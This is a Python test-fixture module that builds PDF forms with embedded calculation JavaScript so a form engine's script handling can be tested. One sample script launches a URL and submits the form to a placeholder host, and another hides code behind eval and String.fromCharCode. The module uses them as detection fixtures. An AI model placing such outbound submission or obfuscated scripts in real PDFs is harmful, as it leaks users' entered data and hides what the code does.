"""Step 68: forms with JavaScript, built by the tests (never a file of the human).

``human_scripts_pdf`` carries the three kinds of calculation scripts of the form of the human
(``formulaire-v1.pdf``, read only on 2026-12-10): a product, a difference
and a ratio, their text copied as it is, the « € » written as in the original (byte \\240 of
PDFDocEncoding), and the order of calculation in ``/AcroForm /CO``. MuPDF's JavaScript lacks
``valueAsString`` and doubles a digit in a global ``replace`` on an empty match: the shim of
app/engine/javascript.py makes these scripts give « 9 000 € », « 1 500 € » and « 4,80 % ».
"""

from __future__ import annotations

import pymupdf

W = pymupdf.Widget

_READ = ('var d=this;function lire(n){var f=d.getField(n);if(!f)return null;'
         'var v=String(f.valueAsString).replace(/\\s/g,"").replace(",",".");if(v==="")return null;'
         'var x=parseFloat(v);return isNaN(x)?null:x;}'
         'function fmt(x,d){var s=x.toFixed(d).replace(".",",");var p=s.split(",");'
         'p[0]=p[0].replace(/\\B(?=(\\d{3})+(?!\\d))/g," ");return p.join(",");}')

PRODUCT = _READ + ('var a=lire("produit_b4_l1"),b=lire("produit_b4_l2"),c=lire("produit_b4_l3");'
                   'event.value=(a===null||b===null||c===null)?"":fmt(a*b*c,0)+" €";')
RATIO = _READ + ('var l=lire("rapport_b2_bloc_5_l8"),v=lire("rapport_b2_bloc_5_l7");'
                 'event.value=(l===null||v===null||v<=0)?"":fmt(l*12/v*100,2)+" %";')
DIFFERENCE = _READ + ('var a=lire("ecart_b5_l2_inv1"),b=lire("ecart_b5_l1_inv1");'
                      'event.value=(a===null||b===null)?"":fmt(a-b,0)+" €";')

INPUTS = ("produit_b4_l1", "produit_b4_l2", "produit_b4_l3",
          "ecart_b5_l1_inv1", "ecart_b5_l2_inv1",
          "rapport_b2_bloc_5_l7", "rapport_b2_bloc_5_l8")
OUTPUTS = {"produit_b4_l4": PRODUCT, "ecart_b5_l3_inv1": DIFFERENCE,
           "rapport_b2_bloc_5_l9": RATIO}
EXPECTED = {"produit_b4_l4": "9 000 €", "ecart_b5_l3_inv1": "1 500 €",
            "rapport_b2_bloc_5_l9": "4,80 %"}
VALUES = {"produit_b4_l1": "2", "produit_b4_l2": "3", "produit_b4_l3": "1500",
          "ecart_b5_l1_inv1": "1000", "ecart_b5_l2_inv1": "2500",
          "rapport_b2_bloc_5_l7": "200000", "rapport_b2_bloc_5_l8": "800"}


def pdf_string(text: str) -> str:
    """``text`` as a PDF literal string in PDFDocEncoding (« € » is \\240)."""
    out = []
    for ch in text:
        if ch in "\\()":
            out.append("\\" + ch)
        elif ch == "€":
            out.append("\\240")
        elif ord(ch) > 126 or ord(ch) < 32:
            raise ValueError(f"no PDFDocEncoding written here for {ch!r}")
        else:
            out.append(ch)
    return "(" + "".join(out) + ")"


def _text(page, name: str, rect, readonly: bool = False) -> int:
    w = W()
    w.field_type = pymupdf.PDF_WIDGET_TYPE_TEXT
    w.field_name = name
    w.field_label = name
    w.rect = pymupdf.Rect(rect)
    w.text_fontsize = 10
    w.field_value = ""
    if readonly:
        w.field_flags = pymupdf.PDF_FIELD_IS_READ_ONLY
    page.add_widget(w)
    return w.xref


def _form(scripts: dict[str, str], extra_inputs=(), title: str = "Formulaire avec calculs") -> bytes:
    """One page: the inputs, then each computed field with its script of calculation, in /CO."""
    doc = pymupdf.open()
    page = doc.new_page(width=595, height=842)
    page.insert_text((50, 40), title, fontsize=14)
    y = 60
    for name in [*INPUTS, *extra_inputs]:
        page.insert_text((50, y + 13), name, fontsize=8)
        _text(page, name, (230, y, 430, y + 18))
        y += 26
    computed = []
    for name in scripts:
        page.insert_text((50, y + 13), name, fontsize=8)
        computed.append((_text(page, name, (230, y, 430, y + 18), readonly=True), name))
        y += 26
    for xref, name in computed:
        doc.xref_set_key(xref, "AA", f"<< /C << /S /JavaScript /JS {pdf_string(scripts[name])} >> >>")
    doc.xref_set_key(doc.pdf_catalog(), "AcroForm/CO", "[" + " ".join(f"{x} 0 R" for x, _n in computed) + "]")
    return doc.tobytes(garbage=3, deflate=True)


def human_scripts_pdf() -> bytes:
    """The three kinds of scripts of the form of the human, on one page (see the head)."""
    return _form(OUTPUTS, title="Recueil, trois calculs")


def simple_calculate_pdf() -> bytes:
    """Calculations Acrobat writes without code of the user: AFSimple_Calculate (sum, product,
    average, minimum, maximum) and the simplified notation (a*b, a-b, a/b, comment BVCALC)."""
    doc = pymupdf.open()
    page = doc.new_page(width=595, height=842)
    page.insert_text((50, 40), "Calculs usuels", fontsize=14)
    names = ["a", "b", "c"]
    y = 60
    for name in names:
        _text(page, name, (230, y, 430, y + 18))
        y += 26
    scripts = {
        "somme": 'AFSimple_Calculate("SUM", new Array ("a", "b", "c"));',
        "produit": 'AFSimple_Calculate("PRD", new Array ("a", "b", "c"));',
        "moyenne": 'AFSimple_Calculate("AVG", new Array ("a", "b", "c"));',
        "minimum": 'AFSimple_Calculate("MIN", new Array ("a", "b", "c"));',
        "maximum": 'AFSimple_Calculate("MAX", ["a", "b", "c"]);',
        "fois": '/** BVCALC a*b EVCALC **/ event.value = AFMakeNumber(getField("a").value) * AFMakeNumber(getField("b").value);',
        "moins": '/** BVCALC a-b EVCALC **/ event.value = AFMakeNumber(getField("a").value) - AFMakeNumber(getField("b").value);',
        "divise": '/** BVCALC a/b EVCALC **/ event.value = AFMakeNumber(getField("a").value) / AFMakeNumber(getField("b").value);',
    }
    computed = []
    for name in scripts:
        computed.append((_text(page, name, (230, y, 430, y + 18), readonly=True), name))
        y += 26
    for xref, name in computed:
        doc.xref_set_key(xref, "AA", f"<< /C << /S /JavaScript /JS {pdf_string(scripts[name])} >> >>")
    doc.xref_set_key(doc.pdf_catalog(), "AcroForm/CO", "[" + " ".join(f"{x} 0 R" for x, _n in computed) + "]")
    return doc.tobytes(garbage=3, deflate=True)


def output_pdf() -> bytes:
    """A form whose calculation of ``produit_b4_l4`` also tries to leave the file (an address
    and a sending of the form) and shows a message: a script of output (red banner)."""
    script = ('app.alert("Bonjour du PDF");app.launchURL("http://exemple.invalid/x");'
              'this.submitForm("http://exemple.invalid/envoi");' + PRODUCT)
    return _form({"produit_b4_l4": script}, title="Calcul qui veut sortir")


def suspect_pdf() -> bytes:
    """A calculation hidden behind eval and String.fromCharCode: a suspect script."""
    script = 'eval(String.fromCharCode(118,97,114,32,120,61,49,59));'
    return _form({"produit_b4_l4": script}, title="Code masque")
